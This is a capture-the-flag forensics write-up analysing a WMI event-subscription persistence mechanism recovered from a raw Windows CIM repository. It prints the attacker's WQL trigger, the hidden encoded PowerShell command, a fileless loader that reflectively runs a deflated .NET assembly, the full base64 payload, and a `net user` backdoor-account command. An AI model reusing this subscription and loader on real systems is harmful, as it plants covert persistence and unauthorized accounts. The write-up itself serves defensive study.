# **After Hours**

Room: https://tryhackme.com/room/hh-afterhours-b090d1f0

Author: xG//05t
Date: August 08, 2026

> **Disclaimer:** Written for educational purposes. All artifacts were supplied by the room and no live system was touched.

> **Note:** The `__FilterToConsumerBinding` record in this repository is orphaned. Every binding oriented WMI parser will report the host clean. If you run one tool and get a negative, you will conclude there is no persistence here. See section 4.

# **Summary**

The room supplies a raw Windows CIM repository with no live host. The briefing describes something authenticating during the small hours with nothing in Startup, Scheduled Tasks, or the registry Run keys.

The persistence is a WMI permanent event subscription. It lives entirely inside the CIM repository, which is why none of the usual autostart locations show anything. An `__EventFilter` polls the system clock and fires hourly on the half hour. It is paired with a `CommandLineEventConsumer` that launches hidden PowerShell. That PowerShell reads a base64 string property off a fabricated WMI class, inflates it with raw deflate, and reflectively loads the result as a .NET assembly. The assembly checks the machine name and adds a local account. The password given to that account is the flag in base64.

Flag: `THM{P4tch_op3ned_th3_BacKd00r}`

# **Background**

Three concepts are needed to follow this room.

**The CIM repository.** WMI stores its class definitions and instances in a database at `C:\Windows\System32\wbem\Repository\`. `OBJECTS.DATA` is the object store, `INDEX.BTR` is a B-tree index into it, and `MAPPING1.MAP` through `MAPPING3.MAP` record which physical pages are live versus stale. The three mapping files are rotating copies used for transactional consistency. All five files together are the repository, and all five are provided here.

**Permanent event subscriptions.** WMI can run code in response to system events without any scheduled task or registry entry. A subscription is three objects working together:

- An `__EventFilter` holds a WQL query describing the event to watch for.
- An `__EventConsumer` describes the action. `CommandLineEventConsumer` launches a process, `ActiveScriptEventConsumer` runs VBScript or JScript, and there are several others.
- A `__FilterToConsumerBinding` joins one filter to one consumer.

All three are stored as objects in the CIM repository. Nothing appears in Task Scheduler, the Run keys, the Startup folder, or the services list. This is why the room says the usual tools do not catch it.

**Why the standard tools fail here.** Autoruns has a WMI tab, but it enumerates subscriptions by querying WMI on a running system. With only a dead repository on disk there is no service to query. That leaves offline parsers, and most of those start from the binding record and resolve outward to the filter and consumer it names. In this repository the binding for the malicious pair is not recoverable, so those parsers find nothing and report a clean host.

# **Attack Chain**

```
OBJECTS.DATA / INDEX.BTR / MAPPING1-3.MAP   (raw CIM repository, no live host)
        |
        v
__EventFilter  EngineTelemetryFilter   (root\cimv2, orphaned binding)
  SELECT * FROM __InstanceModificationEvent WITHIN 60
  WHERE TargetInstance ISA 'Win32_LocalTime' AND TargetInstance.Minute = 30
        |                                        fires hourly at :30
        v
CommandLineEventConsumer  EngineTelemetryConsumer
  cmd /C powershell.exe -Sta -Nop -Window Hidden -enc <UTF-16LE base64>
        |
        v
PowerShell stub
  ([WmiClass]'ROOT\cimv2:Win32_HardwareTelemetry').Properties['ConfigData'].Value
  FromBase64String -> raw DeflateStream -> Assembly::Load().EntryPoint.Invoke()
        |
        v
updates.exe   (.NET PE32, 4096 bytes, fileless, namespace AfterHours)
  guard  Environment.MachineName == "bytelotusdc"
  cmd.exe /c net user patch VEhNe1A0dGNoX29wM25lZF90aDNfQmFjS2QwMHJ9 /add
        |
        v
FLAG  THM{P4tch_op3ned_th3_BacKd00r}
```

# **1. Setup**

Everything here runs on Kali. Working directory used throughout:

```
mkdir -p ~/Desktop/2026_HackerHolidays/Day12_AfterHours
cd ~/Desktop/2026_HackerHolidays/Day12_AfterHours
```

Download the task file from the room and unzip it in that directory. Tooling pulled during the walkthrough:

```
git clone https://github.com/davidpany/WMI_Forensics
git clone https://github.com/darkquasar/WMI_Persistence
git clone https://github.com/ignacioj/WMIParserStr
sudo apt install -y mono-complete
```

`binutils` supplies `strings` and is present by default. `python2` is needed for one tool and is available in the Kali repositories if it is not already installed.

# **2. Artifacts**

The task file unzips to a complete CIM repository.

```
ls -lh
```

```
-rw-rw-r--  1 kali kali 5.8M attachments-1784136288483.zip
-rw-rw-rw-  1 kali kali 4.9M INDEX.BTR
-rw-rw-rw-  1 kali kali  78K MAPPING1.MAP
-rw-rw-rw-  1 kali kali  78K MAPPING2.MAP
-rw-rw-rw-  1 kali kali  78K MAPPING3.MAP
-rw-rw-rw-  1 kali kali  24M OBJECTS.DATA
```

The file set alone tells you what kind of room this is. There is no disk image, no memory capture, no event log, and no live host. The entire investigation happens against `OBJECTS.DATA`, with the other files available if a structured parser needs them.

# **3. First Triage**

Start by confirming the repository has readable string content and getting a sense of the volume.

```
strings -n 8 OBJECTS.DATA | wc -l
```

```
267525
```

A quarter of a million strings. Grepping blindly will drown you, so target the persistence class names first.

```
strings -n 8 OBJECTS.DATA | grep -i "EventFilter\|EventConsumer\|FilterToConsumer" | sort -u
```

```
ActiveScriptEventConsumer
CommandLineEventConsumer
__EventConsumer
__EventConsumerProviderRegistration
__EventFilter
__EventFilter.Name="SCM Event Log Filter"
__FilterToConsumerBinding
LogFileEventConsumer
NTEventLogEventConsumer
NTEventLogEventConsumer.Name="SCM Event Log Consumer"
SMTPEventConsumer
...
```

Everything returned is either a class definition that ships with Windows or the `SCM Event Log Filter` and `SCM Event Log Consumer` pair, which is present on every clean install and is legitimate.

This is the expected result and not a dead end. Instance names are chosen by whoever creates the subscription, so an attacker created filter will never contain the substring `EventFilter` in its name. Grepping class names finds the class definitions, not the instances. Something has to reconstruct the objects.

# **4. Binding Oriented Parsers Return Nothing**

`PyWMIPersistenceFinder.py` from `davidpany/WMI_Forensics` is the usual first choice. It keyword searches `OBJECTS.DATA` for bindings without requiring a full repository parse.

```
python3 WMI_Forensics/PyWMIPersistenceFinder.py OBJECTS.DATA
```

```
TypeError: sequence item 0: expected str instance, bytes found
```

> **Note:** The script is Python 2 era code. It opens the file in binary mode and then joins the results as strings, which `python3` rejects at line 115. Run it under `python2`.

```
python2 WMI_Forensics/PyWMIPersistenceFinder.py OBJECTS.DATA
```

```
    1 FilterToConsumerBinding(s) Found. Enumerating Filters and Consumers...

    Bindings:

        SCM Event Log Consumer-SCM Event Log Filter
                (Common binding based on consumer and filter names, possibly legitimate)
            Consumer: NTEventLogEventConsumer ~ SCM Event Log Consumer ~ sid ~ Service Control Manager
            Filter:
                Filter name:  SCM Event Log Filter
                Filter Query: select * from MSFT_SCMEventLogEvent
```

One binding, and it is the stock one. Cross check with a second tool before believing it.

```
python3 WMI_Persistence/WMIPers.py OBJECTS.DATA
```

```
---> XXX Couldn't find any ActiveScriptEventConsumers XXX

::::::::::::
--> Binding 0 | FilterToConsumerType: NTEventLogEventConsumer | EventFilterName: SCM Event Log Filter | EventConsumerName: SCM Event Log Consumer
 --> EventFilter: select * from MSFT_SCMEventLogEvent
 --> EventConsumer:
::::::::::::
```

Same answer. Two tools agreeing looks like confirmation, but both share one design. They locate `__FilterToConsumerBinding` records first, then follow the filter and consumer names inside each binding to pull those objects. Any filter or consumer whose binding is missing or unrecoverable is invisible to that approach, and the tool reports success rather than an error.

Note also that the second tool returned an empty `EventConsumer` field even for the binding it did find, which is a hint that its object reconstruction is incomplete on this repository.

The correct read at this point is not that the host is clean. It is that both tools share a blind spot and a different enumeration strategy is required.

# **5. Enumerating Filters and Consumers Independently**

`WMIParserStr` walks the repository and enumerates bindings, consumers, and filters as three separate passes. Objects with no recoverable binding are reported with an orphan flag instead of being dropped. That property is what makes it the right tool here.

It is a C# application, so run it under mono.

```
TERM= mono WMIParserStr/bin/Release/WMIParserStr.exe -i OBJECTS.DATA
```

> **Note:** Without `TERM=` this crashes with `System.TypeInitializationException` and the inner message `File must be smaller than 4K`, before reading any input. Mono's console driver rejects terminfo entries larger than 4K and Kali's `xterm-256color` entry exceeds that. Clearing `TERM` skips the terminfo driver entirely. `TERM=xterm` is not sufficient. Piping to `cat` also works, since mono skips the driver when stdout is not a tty.

Running with no arguments prints the usage, which is how the `-i` flag is confirmed:

```
-i Input file (OBJECTS.DATA)
-o Output directory for analysis results
-s Ouput directory to save the strings (not Unicode) of OBJECTS.DATA
```

Output, trimmed to one copy of each unique record:

```
Total Bindings: 1
[Binding]-[NTEventLogEventConsumer]-[SCM Event Log Consumer]-[SCM Event Log Filter]-[False]

Total Consumers: 12
[CommandLineEventConsumer]-[EngineTelemetryConsumer]-[cmd /C powershell.exe -Sta -Nop -Window Hidden -enc JABmAGkAbABlACAAPQ...]-[]-[True]
[CommandLineEventConsumer]-[string]-[CommandLineTemplate]-[]-[True]
[CommandLineEventConsumer]-[CommandLineEventConsumer]-[__EventConsumerProviderRegistration]-[]-[True]

Total EventFilters: 6
[__EventFilter]-[EngineTelemetryFilter]-[SELECT * FROM __InstanceModificationEvent WITHIN 60 WHERE TargetInstance ISA 'Win32_LocalTime' AND TargetInstance.Minute = 30]-[root\cimv2]-[True]
[__EventFilter]-[SCM Event Log Filter]-[select * from MSFT_SCMEventLogEvent]-[root\cimv2]-[False]
```

The output format is `[Type]-[Name]-[Content]-[Other]-[Orphan]`. Reading the important lines:

- `EngineTelemetryFilter` is an `__EventFilter` in `root\cimv2` carrying a WQL query, orphan flag `True`.
- `EngineTelemetryConsumer` is a `CommandLineEventConsumer` whose command template is a hidden PowerShell invocation, orphan flag `True`.
- The `SCM Event Log Filter` line carries orphan flag `False`, matching the one binding that was found.

Both malicious objects exist in the repository and neither has a recoverable binding, which is exactly why the previous two tools saw nothing.

Records are duplicated several times across the raw output. The repository keeps page copies, so the same object appears more than once. Deduplicate before working with the values.

# **6. Reading the Subscription**

Break the WQL query apart:

```
SELECT * FROM __InstanceModificationEvent WITHIN 60
WHERE TargetInstance ISA 'Win32_LocalTime'
  AND TargetInstance.Minute = 30
```

- `__InstanceModificationEvent` fires whenever an instance of some class changes.
- `WITHIN 60` sets the polling interval to 60 seconds.
- `TargetInstance ISA 'Win32_LocalTime'` narrows it to the system clock class, which updates continuously.
- `TargetInstance.Minute = 30` fires only when the minute hand reads 30.

The net effect is execution once per hour, on the half hour, indefinitely. That matches the briefing description of something clocking in for a shift outside the normal rotation. Both names, `EngineTelemetryFilter` and `EngineTelemetryConsumer`, are chosen to look like ordinary vendor telemetry in a list of subscriptions.

The consumer runs `cmd /C powershell.exe -Sta -Nop -Window Hidden -enc <base64>`. The flags suppress the profile and the window, and `-enc` takes a base64 encoded command.

# **7. Decode the Consumer Command**

The `-enc` flag expects UTF-16LE text that has then been base64 encoded. Paste the blob straight from the parser output.

```
echo 'JABmAGkAbABlACAAPQAgACgAWwBXAG0AaQBDAGwAYQBzAHMAXQAnAFIATwBPAFQAXABjAGkAbQB2ADIAOgBXAGkAbgAzADIAXwBIAGEAcgBkAHcAYQByAGUAVABlAGwAZQBtAGUAdAByAHkAJwApAC4AUAByAG8AcABlAHIAdABpAGUAcwBbACcAQwBvAG4AZgBpAGcARABhAHQAYQAnAF0ALgBWAGEAbAB1AGUAOwANAAoAJABvACAAPQAgAE4AZQB3AC0ATwBiAGoAZQBjAHQAIABJAE8ALgBNAGUAbQBvAHIAeQBTAHQAcgBlAGEAbQA7AA0ACgAkAGQAIAA9ACAATgBlAHcALQBPAGIAagBlAGMAdAAgAEkATwAuAEMAbwBtAHAAcgBlAHMAcwBpAG8AbgAuAEQAZQBmAGwAYQB0AGUAUwB0AHIAZQBhAG0AKABbAEkATwAuAE0AZQBtAG8AcgB5AFMAdAByAGUAYQBtAF0AWwBDAG8AbgB2AGUAcgB0AF0AOgA6AEYAcgBvAG0AQgBhAHMAZQA2ADQAUwB0AHIAaQBuAGcAKAAkAGYAaQBsAGUAKQAsAFsASQBPAC4AQwBvAG0AcAByAGUAcwBzAGkAbwBuAC4AQwBvAG0AcAByAGUAcwBzAGkAbwBuAE0AbwBkAGUAXQA6ADoARABlAGMAbwBtAHAAcgBlAHMAcwApADsADQAKACQAYgAgAD0AIABOAGUAdwAtAE8AYgBqAGUAYwB0ACAAQgB5AHQAZQBbAF0AKAAxADAAMgA0ACkAOwANAAoAJAByACAAPQAgACQAZAAuAFIAZQBhAGQAKAAkAGIALAAwACwAMQAwADIANAApADsADQAKAHcAaABpAGwAZQAoACQAcgAgAC0AZwB0ACAAMAApAHsADQAKACAAIAAgACAAJABvAC4AVwByAGkAdABlACgAJABiACwAMAAsACQAcgApADsADQAKACAAIAAgACAAJAByACAAPQAgACQAZAAuAFIAZQBhAGQAKAAkAGIALAAwACwAMQAwADIANAApADsADQAKAH0ADQAKAFsAUgBlAGYAbABlAGMAdABpAG8AbgAuAEEAcwBzAGUAbQBiAGwAeQBdADoAOgBMAG8AYQBkACgAJABvAC4AVABvAEEAcgByAGEAeQAoACkAKQAuAEUAbgB0AHIAeQBQAG8AaQBuAHQALgBJAG4AdgBvAGsAZQAoACQAbgB1AGwAbAAsAEAAKAAsAFsAcwB0AHIAaQBuAGcAWwBdAF0AQAAoACkAKQApAHwATwB1AHQALQBOAHUAbABsAA==' | base64 -d
```

```powershell
$file = ([WmiClass]'ROOT\cimv2:Win32_HardwareTelemetry').Properties['ConfigData'].Value;
$o = New-Object IO.MemoryStream;
$d = New-Object IO.Compression.DeflateStream([IO.MemoryStream][Convert]::FromBase64String($file),[IO.Compression.CompressionMode]::Decompress);
$b = New-Object Byte[](1024);
$r = $d.Read($b,0,1024);
while($r -gt 0){
    $o.Write($b,0,$r);
    $r = $d.Read($b,0,1024);
}
[Reflection.Assembly]::Load($o.ToArray()).EntryPoint.Invoke($null,@(,[string[]]@()))|Out-Null
```

> **Note:** The decoded text is UTF-16LE, so every second byte is a null. Those nulls are invisible in a terminal, which is why plain `base64 -d` is readable here. Add `| iconv -f UTF-16LE -t UTF-8` only when piping the output into something that will not accept embedded nulls.

Reading the stub line by line:

1. Read the `ConfigData` property from the WMI class `ROOT\cimv2:Win32_HardwareTelemetry`.
2. Base64 decode that property value into memory.
3. Push the bytes through a `DeflateStream` in decompress mode, reading 1024 bytes at a time into a `MemoryStream`.
4. Pass the decompressed bytes to `[Reflection.Assembly]::Load()` and invoke the entry point.

`Win32_HardwareTelemetry` is not a real Windows class. It is named to blend in among the genuine `Win32_*` hardware classes. This is the hidden custom configuration data and the malicious class named in the room objectives. The executable never exists as a file. It is a string property on a WMI class, decoded and loaded directly into the PowerShell process.

# **8. Extract ConfigData**

The payload is a much longer base64 string than the stub, so filter by length. A minimum string length of 200 removes almost all repository noise in one step.

```
strings -n 200 OBJECTS.DATA | grep -aoE "[A-Za-z0-9+/]{200,}={0,2}" | sort -u
```

`grep -a` treats the binary file as text, `-o` prints only the matching portion rather than the whole line, and the character class with `={0,2}` matches base64 including its padding. `sort -u` collapses the page duplication.

Two lines come back. The one beginning `JAB` is the PowerShell stub already recovered, since `JAB` is `$` encoded as UTF-16LE base64 and the stub starts with `$file`. The other line is `ConfigData`.

Copy that line into its own file.

```
echo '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' > configdata.b64
```

Decode it to the raw compressed bytes and confirm what you have.

```
base64 -d configdata.b64 > configdata.raw
xxd configdata.raw | head -3
```

```
00000000: ed56 4f6c 5445 18ff de76 2965 814a c100  .VOlTE...v)e.J..
00000010: 9580 8f2d 25e5 dfeb d216 03a4 8596 ee02  ...-%...........
00000020: c5fe 832d c510 1378 fb76 ba7d f0de 9b65  ...-...x.v.}...e
```

No recognizable file magic, which is correct. Compressed data looks like noise.

# **9. Inflate the Payload**

This is the step most likely to stall an attempt. .NET's `DeflateStream` produces raw deflate per RFC 1951, with no zlib header and no gzip header. The common decompressors all expect framing and will refuse the stream:

- `gzip -d` wants the two byte gzip magic and a trailer.
- `zlib-flate -uncompress` and `openssl zlib` want the two byte zlib header.
- Python's `zlib.decompress` fails for the same reason.

Passing a negative window size to zlib tells it to skip header parsing and treat the input as a raw deflate stream. The value `-15` means window size 15, negated.

```
python3 -c "
import zlib
raw = open('configdata.raw','rb').read()
out = zlib.decompressobj(-15).decompress(raw)
open('payload.bin','wb').write(out)
print(len(out), 'bytes')
"
```

```
4096 bytes
```

> **Note:** In CyberChef the recipe is `From Base64` followed by `Raw Inflate`. `Zlib Inflate` fails on this data for the same reason `gzip -d` does.

Identify the result.

```
file payload.bin
xxd payload.bin | head -2
```

```
payload.bin: PE32 executable for MS Windows 4.00 (GUI), Intel i386 Mono/.Net assembly, 3 sections
00000000: 4d5a 9000 0300 0000 0400 0000 ffff 0000  MZ..............
00000010: b800 0000 0000 0000 4000 0000 0000 0000  ........@.......
```

`4d5a` is `MZ`, the DOS header magic that begins every Windows PE. A 4096 byte .NET assembly is small enough that string analysis alone will recover the whole program.

# **10. Analyze the Assembly**

Start with a default `strings` pass.

```
strings -n 5 payload.bin
```

```
updates.exe
Program
AfterHours
mscorlib
System
Object
.ctor
Environment
get_MachineName
String
StringComparison
Equals
System.Diagnostics
ProcessStartInfo
set_FileName
set_Arguments
ProcessWindowStyle
set_WindowStyle
set_CreateNoWindow
Process
Start
Console
WriteLine
```

That is the `#Strings` metadata heap, which holds type and method names. It gives the shape of the program without any of its data. Reading it, the assembly is named `updates.exe` in namespace `AfterHours`, and it reads `Environment.MachineName`, performs a `String.Equals` comparison with a `StringComparison`, builds a `ProcessStartInfo` with a filename and arguments and `CreateNoWindow` set, calls `Process.Start`, and has a `Console.WriteLine` on some branch.

What is missing is every string literal in the program body. .NET stores literals in the `#US` user strings heap encoded as UTF-16LE, and a default `strings` run skips them because every second byte is a null. The wide flag recovers them.

```
strings -el -n 5 payload.bin
```

```
bytelotusdc
cmd.exe
/c net user patch VEhNe1A0dGNoX29wM25lZF90aDNfQmFjS2QwMHJ9 /add
Execution halted: Environment mismatch.
```

> **Note:** `strings -el` is the single most important command in this room. Without it the assembly appears to contain no data at all, and the analysis stops with a program whose behaviour is visible but whose arguments are not.

Combining both passes gives the complete program:

1. Read `Environment.MachineName` and compare it to `bytelotusdc`.
2. On a mismatch, `Console.WriteLine` prints `Execution halted: Environment mismatch.` and the program exits. This is a guard so the payload only detonates on the intended host and does nothing useful in a sandbox.
3. On a match, build a `ProcessStartInfo` for `cmd.exe` with arguments `/c net user patch <password> /add`, set `CreateNoWindow`, and call `Process.Start`. A local account named `patch` is created with no visible window.

For deeper analysis than string recovery, `monodis --output=- payload.bin` disassembles the assembly after `sudo apt install mono-utils`. At this size it is not necessary.

# **11. Flag**

The password argument passed to `net user` is itself base64.

```
echo -n 'VEhNe1A0dGNoX29wM25lZF90aDNfQmFjS2QwMHJ9' | base64 -d; echo
```

```
THM{P4tch_op3ned_th3_BacKd00r}
```

The backdoor account name `patch` reuses the trusted staff character from Day 1 of the same event series.

# **Key Takeaways**

A negative result from a WMI persistence tool means nothing until you know how that tool enumerates. Binding oriented parsers resolve outward from `__FilterToConsumerBinding` records, and an orphaned binding makes the filter and consumer unreachable with no error raised. Running two tools that share that design is not independent verification. `WMIParserStr` enumerates each object type separately and flags orphans, so it is the right first choice against a raw repository.

Direct `strings` and `grep` work against `OBJECTS.DATA` throughout. WQL queries, consumer command templates, and class property values are all stored as plaintext or plain base64. Every parser used here is ultimately locating and framing those same strings.

Two encoding details account for most of the friction. .NET `DeflateStream` emits raw deflate and needs `zlib.decompressobj(-15)` rather than any header expecting decompressor. .NET string literals live in the `#US` heap as UTF-16LE and need `strings -el` rather than a default `strings` run.
